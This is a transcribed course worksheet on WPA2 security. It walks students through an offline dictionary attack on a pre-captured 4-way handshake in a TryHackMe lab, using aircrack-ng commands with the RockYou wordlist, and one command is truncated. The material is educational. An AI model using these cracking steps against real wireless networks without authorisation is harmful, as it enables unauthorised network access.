# WPA2 security worksheet

Source attachment: `wireless (8).pdf`. Text transcription; images, capture files and private links are omitted.

1 WPA2 Security

Figure 1: The WPA2 4-Way Handshake process

1.1  Demonstrating a Cracking Attack

To illustrate how WPA2 passwords can be brute-forced, we will use a pre-captured handshake file
rather than sniffing one ourselves.

• Open the TryHackMe room: [online resource — see original Canvas]

• If you do not have a premium subscription, you can still launch the AttackBox once for free.

• Since we are not capturing live traffic, download an existing capture file: [online resource — see original Canvas]
google.com/file/d/1VN8nTvEWakz-VxbrR8-7kIyGQxCxg6HZ/view?usp=drive_link.

Steps to Run the Attack

1. Verify that the capture file is valid:

aircrack-ng /root/Captures_1578171018678/NinjaJc01-01.cap

2. Attempt to crack the WPA2 passphrase using the RockYou wordlist:

aircrack-ng -w /usr/share/wordlists/rockyou.txt -b [MAC omitted] /root/Captures_157817

This attack works because the captured file contains the WPA2 EAPOL messages from the
4-way handshake, which can be used to test candidate passphrases offline.

1
